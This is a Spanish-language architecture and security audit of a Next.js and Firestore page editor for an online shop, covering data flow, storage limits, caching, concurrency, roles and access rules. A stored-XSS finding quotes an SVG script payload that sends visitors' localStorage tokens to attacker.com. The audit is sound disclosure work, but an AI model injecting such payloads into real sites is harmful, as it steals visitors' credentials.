# Auditoría Arquitectónica Integral: Editor Interno y Persistencia en Firestore

> **Fecha:** Octubre 2026  
> **Estado:** Auditoría Técnica de Solo Lectura (Solo inspección estática y mediciones, 0 modificaciones de datos o código)  
> **Sistema:** Atelier Concept Store (Vaxur / Puro Reset)  
> **Entorno:** Next.js 14.2.9 (App Router) • React 18 • Firebase Client SDK 10.14 • Firebase Admin SDK 12.5 • Tailwind CSS 3.4

---

## 1. Mapa de Arquitectura y Flujo de Datos

### 1.1 Flujo Completo del Ciclo de Vida de una Página

El sistema opera bajo un ciclo dual de estado (**Borrador / Draft** vs **Publicado / Published**), pero implementa canales de comunicación asimétricos entre las distintas páginas del CMS (`home`, `about`, `catalog`, `brands`):

```
[Administrador en Editor]
         │
         ├── (1) Modificación interactiva (Canvas / Inspector / FreeTransform)
         │       └── Mutación del estado local en React (useState / past / future)
         │
         ├── (2) Autoguardado (Solo en 'Sobre Nosotros', debounce 1000ms)
         │       o Guardado manual de Borrador (Inicio, Catálogo, Marcas)
         │       └── services/*.js invoca API Route (/api/admin/*) con Bearer Token
         │
         ├── (3) API de Servidor (/api/admin/homepage o /api/admin/pages/[pageId])
         │       ├── Verificación de privilegios de Admin (verifyAdmin)
         │       ├── Sanitización y extracción de imágenes Base64
         │       └── Persistencia con Firebase Admin SDK en Firestore:
         │           doc.set({ id, draft: payload, published: prev.published, updatedAt })
         │
         ├── (4) Publicación en Tienda Viva ("Publicar")
         │       ├── services/*.js invoca API Route con action: 'publish'
         │       ├── Firebase Admin SDK sobrescribe tanto 'draft' como 'published':
         │       │   doc.set({ id, draft: payload, published: payload, publishedAt, updatedAt })
         │       └── Disparo de eventos en cliente (CustomEvent 'homepage-updated', localStorage)
         │
         └── (5) Renderizado Público en Storefront
                 ├── Frontend solicita datos:
                 │   - GET /api/homepage (con caché en memoria 30s)
                 │   - y/o suscripción onSnapshot directa a Firestore desde el navegador
                 └── PageRenderer / SectionRenderer / ContainerRenderer / ElementRenderer
```

### 1.2 Archivos Involucrados por Cada Paso

| Paso del Ciclo | Archivo Responsable | Responsabilidad Específica |
| :--- | :--- | :--- |
| **Página Contenedora Admin** | `app/[locale]/admin/homepage/page.jsx` | Carga inicial del borrador de portada (`getAdminHomepage`), estado de guardado/publicación, alimentación de `sharedData` (productos, categorías). |
| **Orquestador Principal** | `components/admin/HomepageEditor.jsx` | Control de pestañas de páginas (`home`, `catalog`, `brands`, `about`), zoom, selector de experiencia (*Easy* vs *Pro*), historial Undo/Redo en memoria, autoguardado de *About*. |
| **Modo Fácil (Vista Simplificada)** | `components/admin/SimpleEditorView.jsx` | Vista visual monolítica alternativa para administradores noveles; replica inspectores y previsualizaciones de las 4 páginas. |
| **Canvas & Mockups** | `components/admin/mockups/RealisticLaptop.jsx`<br>`components/admin/mockups/RealisticPhone.jsx` | Marcos físicos con escalado dinámico (`data-canvas-scale`) y simulación responsive 1:1. |
| **Manipulación Interactiva** | `components/builder/FreeTransformWrapper.jsx`<br>`components/builder/SectionDividerHandle.jsx`<br>`components/builder/SectionHeightResizeHandle.jsx` | Arrastre y suelta libre (X, Y), redimensionado con topes inteligentes anti-colapso, ajuste de padding vertical por viewport. |
| **Inspección de Propiedades** | `components/admin/Inspector.jsx`<br>`components/admin/CatalogInspector.jsx`<br>`components/admin/BrandsInspector.jsx` | Formularios laterales de edición de estilos, tipografías, fondos, márgenes, alineaciones y metadatos. |
| **Motor de Renderizado** | `components/builder/PageRenderer.jsx`<br>`components/builder/SectionRenderer.jsx`<br>`components/builder/ContainerRenderer.jsx`<br>`components/builder/ElementRenderer.jsx` | Jerarquía declarativa de presentación compartida entre el editor y la tienda pública. |
| **Capa de Abstracción de Servicios** | `services/homepage.js`<br>`services/about.js`<br>`services/catalogSettings.js`<br>`services/brandsPage.js` | Desacopla la UI de Firebase; conmuta automáticamente entre `devAdapter` (local) y llamadas HTTP/Firestore real. |
| **Endpoints Backend (Admin)** | `app/api/admin/homepage/route.js`<br>`app/api/admin/pages/[pageId]/route.js`<br>`app/api/admin/settings/route.js` | Recepción de mutaciones con Firebase Admin SDK (escrituras seguras fuera del navegador). |
| **Endpoint Backend (Público)** | `app/api/homepage/route.js` | Lectura acelerada con caché en memoria (TTL 30s) y cabeceras HTTP de revalidación. |
| **Páginas Públicas Storefront** | `app/[locale]/(storefront)/page.jsx`<br>`app/[locale]/(storefront)/about/page.jsx`<br>`app/[locale]/(storefront)/categories/page.jsx`<br>`app/[locale]/(storefront)/marcas/page.jsx` | Consumo de datos publicados y montaje de renderizadores en modo `live`. |

---

### 1.3 Diagrama Mermaid de Arquitectura y Flujo de Datos

```mermaid
flowchart TD
    subgraph Client_Admin["Área de Administración (/admin/homepage)"]
        UI["HomepageEditor.jsx / SimpleEditorView.jsx"]
        Insp["Inspector.jsx / CatalogInspector.jsx / BrandsInspector.jsx"]
        Trans["FreeTransformWrapper.jsx / SectionDividerHandle.jsx"]
        Canvas["RealisticLaptop.jsx / RealisticPhone.jsx"]
        LocalState["Estado React: currentPage, aboutData, catalogConfig (past/future)"]
        
        UI --> LocalState
        Insp --> LocalState
        Trans --> LocalState
        LocalState --> Canvas
    end

    subgraph Services_Layer["Capa de Servicios (/services)"]
        SHome["services/homepage.js"]
        SAbout["services/about.js"]
        SCat["services/catalogSettings.js"]
        SBrands["services/brandsPage.js"]
    end

    subgraph API_Routes["API Routes (Node.js Next.js Server)"]
        AuthMid["lib/utils/auth.js (verifyAdmin)"]
        APIExtHome["PUT /api/admin/homepage"]
        APIExtPages["POST/PUT /api/admin/pages/[pageId]"]
        APIPubHome["GET /api/homepage (In-Memory Cache TTL 30s)"]
    end

    subgraph Firestore_DB["Cloud Firestore"]
        FSPagesHome[("pages/home")]
        FSPagesAbout[("pages/about")]
        FSPagesCatalog[("pages/catalog")]
        FSSettingsCat[("settings/catalog_config")]
        FSPagesBrands[("pages/brands")]
    end

    subgraph Storefront_Public["Storefront Público (Cliente Final)"]
        StoreHome["app/[locale]/(storefront)/page.jsx"]
        StoreAbout["app/[locale]/(storefront)/about/page.jsx"]
        StoreCat["app/[locale]/(storefront)/categories/page.jsx"]
        StoreBrands["app/[locale]/(storefront)/marcas/page.jsx"]
        Renderers["PageRenderer.jsx -> SectionRenderer.jsx -> ElementRenderer.jsx"]
    end

    %% Flujo de Guardado y Publicación
    LocalState -->|Guardar Borrador / Publicar| SHome & SAbout & SCat & SBrands
    SHome --> APIExtHome
    SAbout & SCat & SBrands --> APIExtPages
    
    APIExtHome --> AuthMid
    APIExtPages -.->|⚠️ Alerta: try/catch ignora error| AuthMid
    
    APIExtHome -->|Admin SDK set()| FSPagesHome
    APIExtPages -->|Admin SDK set()| FSPagesAbout & FSPagesCatalog & FSSettingsCat & FSPagesBrands

    %% Flujo de Lectura Pública
    FSPagesHome --> APIPubHome
    APIPubHome --> StoreHome
    FSPagesHome -.->|onSnapshot redundante| StoreHome
    FSPagesAbout --> StoreAbout
    FSSettingsCat & FSPagesCatalog --> StoreCat
    FSPagesBrands --> StoreBrands
    
    StoreHome & StoreAbout --> Renderers
```

---

## 2. Modelo de Datos en Firestore

### 2.1 Colecciones y Documentos Canónicos

| Colección | Documento | Uso Principal | Consumidor Público | Consumidor Editor |
| :--- | :--- | :--- | :--- | :--- |
| `pages` | `home` | Estructura completa de la portada (secciones, contenedores, elementos). | `app/[locale]/(storefront)/page.jsx` | `HomepageEditor.jsx` (Modo Home) |
| `pages` | `about` | Página "Sobre Nosotros" (historia, narrativa, halo, split editorial). | `app/[locale]/(storefront)/about/page.jsx` | `AboutCanvasPreview.jsx` |
| `pages` | `brands` | Configuración de cabecera y fondos de la página de marcas. | `app/[locale]/(storefront)/marcas/page.jsx` | `BrandsCanvasPreview.jsx` |
| `pages` | `catalog` | Espejo de configuración del catálogo de productos. | Fallback en servicios | `CatalogCanvasPreview.jsx` |
| `settings` | `catalog_config` | Configuración canónica activa del catálogo (tarjetas, filtros, columnas). | `app/[locale]/(storefront)/categories/page.jsx` | `CatalogCanvasPreview.jsx` |
| `settings` | `store_config` | Ajustes globales de tienda (tonos de tema, emails de contacto, envíos). | `app/[locale]/layout.js`, Header, Footer | Ajustes de tema en editor |

---

### 2.2 Estructura Real de Documentos (Ejemplos Reales Sanitizados)

#### A) Portada (`pages/home`)
El documento raíz contiene dos copias completas de la jerarquía: `draft` y `published`:

```json
{
  "id": "home",
  "updatedAt": "2026-10-21T16:00:00.000Z",
  "publishedAt": "2026-10-21T16:05:00.000Z",
  "draft": {
    "id": "home",
    "status": "draft",
    "updatedAt": "2026-10-21T16:00:00.000Z",
    "sections": [
      {
        "id": "sec_muzw8god_fmtl",
        "name": "Banner Principal",
        "type": "hero",
        "order": 0,
        "visibility": { "desktop": true, "mobile": true, "active": true },
        "responsive": { "hideOnDesktop": false, "hideOnMobile": false },
        "style": {
          "backgroundColor": "#090d16",
          "paddingY": "py-24 sm:py-36",
          "ambientGlow": true,
          "backgroundType": "pattern",
          "surface": "default",
          "patternType": "dots",
          "patternColor": "#6f64a6",
          "backgroundPositionDesktop": "50% 50%",
          "backgroundPositionMobile": "50% 50%"
        },
        "viewports": {
          "desktop": { "paddingTop": 96, "paddingBottom": 96, "hidden": false, "backgroundPosition": "50% 50%" },
          "mobile": { "paddingTop": 64, "paddingBottom": 64, "hidden": false, "backgroundPosition": "50% 50%" }
        },
        "animation": { "type": "none" },
        "containers": [
          {
            "id": "cont_muzw8god_vd17",
            "layout": "stack",
            "style": { "maxWidth": "max-w-4xl", "alignItems": "center", "justifyContent": "center" },
            "responsive": { "mobileLayout": "flex-col" },
            "elements": [
              {
                "id": "el_muzw8goe_5f96",
                "type": "heading",
                "content": {
                  "text": "Resetear armarios\nsin vaciar bolsillos.",
                  "level": "h2"
                },
                "style": {
                  "fontFamily": "font-sans",
                  "fontWeight": "font-extrabold",
                  "fontStyle": "normal",
                  "color": "#ffffff",
                  "textColor": "#ffffff",
                  "alignment": "left",
                  "mobileAlignment": "left"
                },
                "responsive": { "hideOnDesktop": false, "hideOnMobile": false },
                "visibility": { "active": true },
                "viewports": {
                  "desktop": {
                    "x": 0, "y": 0, "width": "", "height": "", "zIndex": 1,
                    "fontSize": "", "computedFontSize": "58px", "lineHeight": "1.05",
                    "textAlign": "left", "color": "#ffffff", "hidden": false
                  },
                  "mobile": {
                    "x": 0, "y": 0, "width": "", "height": "", "zIndex": 1,
                    "fontSize": "", "computedFontSize": "30px", "lineHeight": "1.15",
                    "textAlign": "left", "color": "#ffffff", "hidden": false
                  }
                }
              }
            ]
          }
        ]
      }
    ]
  },
  "published": { "/* estructura idéntica a draft cuando se publica */" }
}
```

#### B) Catálogo de Productos (`settings/catalog_config`)
Estructura plana y orientada a configuración visual de tienda:

```json
{
  "id": "catalog_config",
  "title": "Catálogo de Productos",
  "subtitle": "Explora nuestra selección completa con envíos rápidos y garantía de calidad",
  "backgroundColorLight": "",
  "backgroundColorDark": "",
  "banner": {
    "enabled": true,
    "text": "✨ Envío gratuito en todos los pedidos superiores a 50€ | Entrega en 24-48h",
    "bgColor": "#0f172a",
    "textColor": "#ffffff"
  },
  "layout": {
    "columnsDesktop": 4,
    "columnsMobile": 2,
    "gap": "normal",
    "filtersPosition": "sidebar",
    "stickyFilters": true
  },
  "cards": {
    "shape": "cuadrado_redondeado",
    "style": "double_bezel",
    "showQuickAdd": true,
    "showRating": true,
    "showBadge": true,
    "showCategoryPill": true,
    "hoverEffect": "lift"
  },
  "pagination": { "itemsPerPage": 12 },
  "updatedAt": "2026-10-21T16:00:00.000Z"
}
```

---

### 2.3 Mecánica de Almacenamiento Interno

1. **Aislamiento de Viewports (Dual Viewport Engine en `lib/builder/viewport.js`):**
   - Cada elemento contiene `element.viewports.desktop` y `element.viewports.mobile`.
   - Modificar las coordenadas `x`, `y`, `width`, `height`, `fontSize` o `alignment` en el simulador móvil se aísla mediante `buildIsolatedElementUpdate` y jamás muta los campos del escritorio.
2. **Visibilidad Condicional:**
   - Redundancia triple: `visibility.active` (booleano), `responsive.hideOnDesktop` / `responsive.hideOnMobile`, y `viewports.desktop.hidden` / `viewports.mobile.hidden`. El renderizador comprueba las 3 capas para decidir si oculta con CSS (`hidden md:block`) o desmonta del DOM.
3. **Internacionalización (i18n):**
   - El editor persiste los textos en el idioma base (generalmente español).
   - En la web pública, `ElementRenderer.jsx` envuelve los textos con `translate(content.text)` mediante el hook `useI18n()`, apoyándose en el diccionario dinámico de `translationsMap.js` y la colección `translations` de Firestore.
   - Existe una acción masiva en el editor (`handleTranslatePageAction` en `HomepageEditor.jsx:500`) que extrae todos los textos con `extractTextsFromPage()` y llama a `/api/translate` para pre-generar traducciones a inglés y francés.
4. **Imágenes (Storage vs Base64 vs URLs externas):**
   - En `services/storage.js`, el cliente puede subir a Firebase Storage (`uploadBytes`).
   - En `app/api/admin/upload/route.js`, las imágenes se procesan en servidor con `adminStorage` hacia Google Cloud Storage, con fallback a guardado en `public/uploads/products`.
   - En `app/api/admin/pages/[pageId]/route.js`, existe la función `saveBase64ImagesRecursively` que intercepta imágenes en Base64 (`data:image/...`). Sin embargo, en entornos Vercel (`process.env.VERCEL`), **no escribe en disco y deja la cadena Base64 íntegra en el JSON de Firestore**, lo que representa un riesgo inminente de desbordamiento de documento.
5. **Historial y Versionado:**
   - **En Firestore no existe historial ni control de versiones.** El documento únicamente almacena el último `draft` y el último `published`. No hay subcolección de auditoría de cambios ni capacidad de revertir a una fecha anterior.
   - El mecanismo de Deshacer/Rehacer (`past` / `future`) reside **100% en la memoria RAM del navegador del administrador** (`useState` limitado a los últimos 30 pasos). Si el usuario recarga la página o cierra la pestaña, el historial se destruye.

---

### 2.4 Inventario Completo de Tipos de Elemento

Analizado en `lib/builder/schema.js`, `components/admin/ElementLibrary.jsx`, `components/builder/ElementRenderer.jsx` y en las páginas especializadas:

| Tipo de Elemento (`type`) | Definido en Schema | Disponible en Librería UI | Renderizado en `ElementRenderer` | ¿Dónde existe actualmente? | Estado / Diagnóstico |
| :--- | :---: | :---: | :---: | :--- | :--- |
| `heading` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Sobre Nosotros | **Común**. Soporta texto plano y SVG inline. |
| `paragraph` / `text` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Sobre Nosotros | **Común**. Texto plano multilínea. |
| `rich_text` | ✅ Sí | ❌ No | ✅ Sí | Huérfano en código | **Incompleto**. Renderiza HTML crudo sin sanitizar; no está en la paleta del editor. |
| `button` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Sobre Nosotros | **Común**. Soporta liquid glass, formas, flechas y enlaces. |
| `button_group` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Específico de portada. |
| `search` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Catálogo (hardcoded), Marcas (hardcoded) | **Duplicado**. En inicio es un elemento del builder; en catálogo y marcas es JSX estático propio. |
| `image` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Sobre Nosotros | **Común**. Soporta recorte (`cropUtils`) y posicionamiento. |
| `video` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Específico de portada (Hero Video). |
| `icon` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Soporta Lucide Icons dinámicos. |
| `logo` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Elemento básico de texto/imagen corporativa. |
| `divider` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Separador horizontal básico de contenedor. |
| `spacer` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Espaciador de altura fija. |
| `badge` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Sobre Nosotros, Marcas (hardcoded) | **Común**. En marcas está hardcodeado en la cabecera. |
| `quote` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Específico de testimonios o citas editoriales. |
| `statistic` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Métricas con número + etiqueta. |
| `accordion` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Acordeón colapsable para FAQs. |
| `product_grid` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio, Catálogo | **Duplicado**. En inicio es un bloque configurable; en `/categories` es una vista completa no administrable por el builder. |
| `category_grid` | ✅ Sí | ✅ Sí | ✅ Sí | Inicio | Rejilla interactiva de categorías activas. |
| **Separadores de Sección** | N/A | N/A | `SectionDividerVisual.jsx` | Inicio, Sobre Nosotros | Sistema independiente acoplado entre secciones (olas, curvas, sesgos). |
| **Halo / Orbit (Complejos)** | N/A | N/A | `interactive-complex/*` | Sobre Nosotros (`about`) | **Desacoplados por diseño.** Código Three.js / CSS especializado; no usan el catálogo de elementos. |

---

### 2.5 Medidas Reales de Almacenamiento y Lecturas

#### A) Tamaño Real en Bytes (Medición Directa de Serialización JSON)

| Documento Firestore | Tamaño Solo Borrador (`draft`) | Tamaño Documento Completo (`draft` + `published`) | % Ocupado del Límite de 1 MiB (1,048,576 B) | Margen de Seguridad |
| :--- | :---: | :---: | :---: | :--- |
| `pages/home` | **30,875 B** (~30.1 KiB) | **61,824 B** (~60.4 KiB) | **5.90%** | Seguro, siempre que no se inyecten imágenes Base64. |
| `pages/about` | **8,180 B** (~8.0 KiB) | **16,435 B** (~16.1 KiB) | **1.57%** | Seguro. |
| `settings/catalog_config` | N/A | **2,258 B** (~2.2 KiB) | **0.21%** | Muy ligero. |
| `pages/brands` | N/A | **984 B** (~1.0 KiB) | **0.09%** | Mínimo. |

> [!WARNING]
> **Riesgo Crítico de Desbordamiento:** Si un usuario pega una fotografía en Base64 en un elemento `image` o en un bloque editorial de `about`, una imagen típica de cámara móvil (3 MB a 8 MB) o su versión codificada (4 MB a 11 MB) provocará el rechazo fulminante de Firestore (`RESOURCE_EXHAUSTED` / `Document too large`). El sistema de fallback local en `app/api/admin/pages/[pageId]/route.js:29` **no opera en Vercel**, dejando las cadenas Base64 en el cuerpo del documento.

#### B) Consumo de Lecturas en Firestore

1. **Por Carga de la Web Pública (Visitante en Portada `/`):**
   - **Llamada API (`GET /api/homepage`):** 0 lecturas si responde la caché en memoria (TTL 30s); 1 lectura si la caché expiró o es una nueva instancia serverless.
   - **Suscripción en tiempo real (`useHomepage.js:66` -> `subscribeHomepage`):** **1 lectura inmediata** generada por el listener `onSnapshot` del Client SDK en `pages/home`.
   - **Productos Destacados (`useProducts`):** 1 a 8 lecturas de documentos de la colección `products`.
   - **Categorías (`useCategories`):** 5 a 15 lecturas de la colección `categories`.
   - **Ajustes de Catálogo (`useCatalogSettings`):** 1 lectura vía `onSnapshot` a `settings/catalog_config`.
   - **Total estimado por carga inicial limpia:** **~10 a 25 lecturas de Firestore por visitante** (duplicando innecesariamente la portada entre API y `onSnapshot`).
2. **Por Sesión Típica de Edición (Administrador en `/admin/homepage` durante 20 minutos):**
   - **Carga inicial:** Descarga `pages/home` (1), `pages/about` (1), `settings/catalog_config` (1), `pages/brands` (1), `settings/store_config` (1), `products` (hasta 50), `categories` (~10). Subtotal inicial: **~65 lecturas**.
   - **Edición en Portada (`home`):** 0 lecturas durante la manipulación gráfica. Al pulsar "Guardar Borrador" o "Publicar": **1 lectura** (`doc.get()` previo para verificar existencia) + **1 escritura**.
   - **Edición en Sobre Nosotros (`about`):** Debido al **autoguardado con debounce de 1000ms** (`HomepageEditor.jsx:297`), cada pausa en la mecanografía desencadena un `POST` a `/api/admin/pages/about`. Si el administrador realiza 25 ajustes de texto: genera **25 lecturas** (por el `doc.get()` previo en servidor) + **25 escrituras**.

---

## 3. Mecanismos de Lectura, Escritura y Concurrencia

### 3.1 Quién Escribe y Quién Lee

- **Escritura:**  
  Las reglas de seguridad de Firestore (`firestore.rules:413-416`) establecen explícitamente:
  ```
  match /pages/{pageId} {
    allow read: if true;
    allow write: if false;
  }
  ```
  Esto significa que **las escrituras desde el cliente están 100% prohibidas**. Por tanto:
  - Todo guardado legítimo debe canalizarse a través de las API Routes (`/api/admin/homepage`, `/api/admin/pages/[pageId]`), las cuales operan con el **Firebase Admin SDK** (`adminDB`) con privilegios de superusuario.
  - Los intentos de guardado directo mediante `setDoc(doc(db, 'pages', 'home'), ...)` que figuran como fallback en `services/homepage.js:295` son **código muerto** en producción: son rechazados de inmediato con error `permission-denied`.
- **Lectura:**  
  Híbrida. La web pública lee a través de endpoints de servidor (`GET /api/homepage`) y simultáneamente abre listeners `onSnapshot` directos desde el cliente aprovechando la regla `allow read: if true;`.

---

### 3.2 Estrategia de Caché y Revalidación

- **Caché en Memoria (`app/api/homepage/route.js:9`):**  
  Implementa un singleton en memoria Node.js con un TTL de 30 segundos (`CACHE_TTL_MS = 30 * 1000`) y cabeceras HTTP `Cache-Control: public, max-age=30, s-maxage=120, stale-while-revalidate=600`.
- **Falta de Revalidación Proactiva (ISR):**  
  Al publicar cambios en el editor (`PUT /api/admin/homepage`), **no se ejecuta `revalidatePath('/')` ni `revalidateTag('homepage')`**. La caché en memoria no se invalida de forma explícita al publicar. Si hay múltiples lambdas o instancias de Vercel, los visitantes pueden recibir versiones desfasadas durante 30 a 120 segundos.
- **Caché Local del Navegador:**  
  Se persiste una copia en `localStorage` (`core_reset_homepage_cache_published`). Esto permite que el usuario vea la portada en 0 ms al entrar, pero si se desincroniza, requiere que el evento `homepage-updated` o el snapshot de red sobrescriba el estado.

---

### 3.3 Concurrencia y Control de Colisiones

- **Estrategia Actual: Last-Write-Wins Absoluto.**  
  Ni Firestore ni las API Routes implementan control de concurrencia optimista (ETags, `if-match`, o transacciones condicionadas al campo `updatedAt`).
- **Escenario Multi-Admin:**  
  Si el Admin A y el Admin B abren el editor simultáneamente:
  1. El Admin A modifica el Hero y pulsa Guardar a las 16:00:00.
  2. El Admin B, que tenía cargado el documento desde las 15:58:00, cambia el Banner Promocional y pulsa Guardar a las 16:00:05.
  3. El guardado del Admin B **sobrescribe íntegramente todo el documento**, destruyendo los cambios que el Admin A acababa de publicar, sin aviso ni advertencia de conflicto.

---

### 3.4 Atomicidad y Fallos Parciales

- Las API Routes usan `docRef.set(finalRecord)`. A nivel de Firestore, la escritura de ese documento individual es atómica.
- Sin embargo, a nivel de negocio el proceso **no es atómico**:
  1. Si un guardado en `app/api/admin/pages/[pageId]/route.js` procesa imágenes Base64 y escribe archivos en `public/uploads/`, pero luego `docRef.set()` falla por tamaño excesivo, los archivos de imagen quedan huérfanos en disco.
  2. Si el guardado falla en servidor, la UI del editor ya ha mutado el estado de React y suele requerir que el administrador refresque para recuperar la versión real de Firestore.

---

## 4. Sistema de Texto Actual

### 4.1 Modelo de Almacenamiento y Renderizado

Actualmente coexisten dos enfoques diametralmente opuestos para los textos:

1. **Textos Estructurados (`heading`, `paragraph`, `text`, `quote`, `badge`, `button`):**
   - **Formato:** Cadena de texto plano con saltos de línea literales (`\n`) en `element.content.text`.
   - **Renderizado:** Elemento HTML semántico (`<h2>`, `<p>`) con atributo `contentEditable={isEditMode}`.
   - **Edición en Vivo:** `ElementRenderer.jsx:148` captura `e.target.innerText` en el evento `onBlur`. Al pulsar Enter (`ElementRenderer.jsx:260`), intercepta el teclado y ejecuta `document.execCommand("insertLineBreak")`.
   - **Estilizado:** Todas las propiedades de tipografía, tamaño, peso y color se aplican **al contenedor del elemento completo** a través de:
     - `element.style.fontFamily`: Clase básica (`font-sans`, `font-serif`, `font-mono`) o ID de fuente del proyecto (`pf:space-grotesk`).
     - `element.style.fontWeight`: `font-normal` o `font-bold`.
     - `element.style.fontStyle`: `normal` o `italic`.
     - `element.viewports.desktop.color`: Valor hexadecimal limpio.
     - `element.viewports.desktop.fontSize`: Tamaño en píxeles.
2. **Texto Enriquecido (`rich_text`):**
   - **Formato:** Cadena HTML en `element.content.html`.
   - **Renderizado:** `dangerouslySetInnerHTML={{ __html: content.html || content.text || "" }}`.
   - **Estado:** Sin barra de herramientas activa en el editor principal (huérfano en `ElementLibrary.jsx`).

---

### 4.2 Soporte de Formato Parcial (Por Palabra)

> [!IMPORTANT]
> **El sistema actual NO admite formato parcial.**  
> Es técnicamente imposible cambiar el color, la tipografía o el peso de una única palabra dentro de un `heading` o `paragraph` con el modelo actual.

**Causas Técnicas:**
1. El modelo de datos solo admite un string primitivo en `content.text`.
2. Las propiedades tipográficas residen en `element.style`, afectando uniformemente a todo el nodo.
3. El manejador `onBlur` lee `e.target.innerText`, por lo que cualquier etiqueta HTML que se inyectase mediante la selección se purga o se destruye al guardar.

**Qué Haría Falta para Admitirlo:**
- Migrar el almacenamiento de `content.text` hacia un árbol de nodos (AST estructurado) o marcado HTML controlado.
- Un motor de selección y manipulación de rangos (`Selection` / `Range` API o un editor de bloques como Tiptap/Lexical).
- Un esquema de datos que admita spans con atributos (ej: `[{ text: "Resetear ", bold: true }, { text: "armarios", color: "#FF5E00" }]`).

---

### 4.3 Saneamiento y Vulnerabilidad XSS (Cross-Site Scripting)

> [!CAUTION]
> **Vulnerabilidad de XSS Almacenado (Stored XSS):**
> 1. En `components/builder/ElementRenderer.jsx:413`, el elemento `rich_text` ejecuta:
>    ```javascript
>    dangerouslySetInnerHTML={{ __html: content.html || content.text || "" }}
>    ```
>    **sin pasar por DOMPurify ni por ninguna función de saneamiento.**
> 2. En `components/shared/InlineSvg.jsx:115`, los gráficos SVG vectoriales se renderizan con:
>    ```javascript
>    dangerouslySetInnerHTML={{ __html: processedSvg }}
>    ```
>    Si un atacante o usuario con acceso inyecta código malicioso en el SVG (por ejemplo, `<svg><script>fetch('https://attacker.com/steal?token=' + localStorage.getItem('token'))</script></svg>`), el script se ejecutará en el navegador de todos los visitantes y clientes de la tienda.
> 3. En `app/api/admin/homepage/route.js:70` y `app/api/admin/pages/[pageId]/route.js:146`, **no existe ningún middleware de saneamiento HTML** antes de persistir en Firestore.

---

## 5. Roles, Autenticación y Seguridad

### 5.1 Procedencia y Jerarquía del Rol

El rol de un usuario se determina mediante una combinación híbrida de 3 capas:

```
[Firebase Auth Custom Claim] (request.auth.token.admin == true)
               ▲
               │ Sincronización cruzada automática (lib/utils/auth.js:62)
               ▼
[Documento Firestore] (users/{uid}.role == 'admin' o isAdmin == true)
               ▲
               │ Concesión vía 4 Palabras Secretas
               ▼
[Colección 'claves' en Firestore] (app/api/auth/claim-admin/route.js)
```

1. **Custom Claims en Firebase Auth:**
   - La fuente criptográficamente segura gobernada por el Admin SDK: `adminAuth.setCustomUserClaims(uid, { admin: true })`.
   - Se valida en backend mediante `verifyIdToken(token)`.
2. **Campo en Documento Firestore (`users/{uid}`):**
   - Campo `role: 'admin'` y `isAdmin: true`.
3. **Mecanismo de Elevación por Palabras Clave (`claim-admin`):**
   - El endpoint `POST /api/auth/claim-admin` consulta en tiempo real las colecciones privadas `claves` y `clavesadmin`. Si el usuario envía las 4 palabras correctas, el servidor le otorga el Custom Claim y actualiza su documento en Firestore.

---

### 5.2 Redundancias, Contradicciones y Auto-Reparación

- **Redundancia Existente:** El rol de administrador está duplicado entre el JWT de Auth y el documento `users/{uid}`.
- **Mecanismo de Auto-Curación (`lib/utils/auth.js:40-75`):**
  - Si el token JWT tiene `admin: true` pero Firestore no tiene `role: 'admin'`, una tarea asíncrona en servidor actualiza Firestore con `{ role: 'admin', isAdmin: true }`.
  - Si el token JWT no tiene el claim pero el documento en Firestore tiene `role: 'admin'`, el servidor le otorga inmediatamente el Custom Claim en Auth.
- **¿Qué ocurre si se revoca un admin en Firestore?**  
  Si un administrador elimina el rol en Firestore pero el usuario aún conserva su token JWT en el cliente, el Custom Claim seguirá siendo válido hasta que el token expire (hasta 60 minutos), a menos que se fuerce la revocación (`checkRevoked: true`).

---

### 5.3 Blindaje contra Escalada de Privilegios en Perfil

- **En Firestore Rules (`firestore.rules:346-350`):**
  ```
  match /users/{userId} {
    allow read: if isOwner(userId) || isAdmin();
    allow write: if false;
  }
  ```
  El cliente tiene **0 permisos de escritura directa** en su propio documento de usuario.
- **En API de Perfil (`app/api/user/profile/route.js:317-320`):**
  En el método `PUT`, el servidor desinfecta explícitamente el payload antes de guardar:
  ```javascript
  const safeData = { ...validatedData };
  delete safeData.role;
  delete safeData.uid;
  delete safeData.admin;
  ```
  **Conclusión:** Un usuario estándar no puede modificarse a sí mismo el campo `role` ni mediante Firestore directo ni mediante la API de perfil.

---

### 5.4 Auditoría de Reglas de Storage

> [!WARNING]
> **Ausencia de `storage.rules` en el Repositorio:**
> No existe ningún archivo `storage.rules` bajo control de versiones en este proyecto (a diferencia de `firestore.rules`).  
> Si las reglas configuradas en Firebase Console son las predeterminadas (`allow write: if request.auth != null;`), cualquier usuario autenticado de la tienda (incluyendo compradores normales) podría subir o borrar archivos arbitrarios en el bucket de Storage usando el SDK de cliente.

---

### 5.5 Rutas API de Administración y Protección en Servidor

Todas las rutas administrativas se encuentran bajo `/api/admin/*`. A continuación, el análisis de su verificación de seguridad en servidor:

| Ruta API | Métodos | Protección en Servidor | Estado de Seguridad |
| :--- | :---: | :--- | :--- |
| `/api/admin/homepage` | `GET`, `PUT` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/categories` | `GET`, `POST`, `PUT`, `DELETE` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/products` | `GET`, `POST`, `PUT`, `DELETE` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/inventory` | `GET`, `PUT` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/orders` | `GET`, `PUT`, `POST` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/promotions` | `GET`, `POST`, `PUT`, `DELETE` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/settings` | `GET`, `PUT` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/upload` | `POST`, `DELETE` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
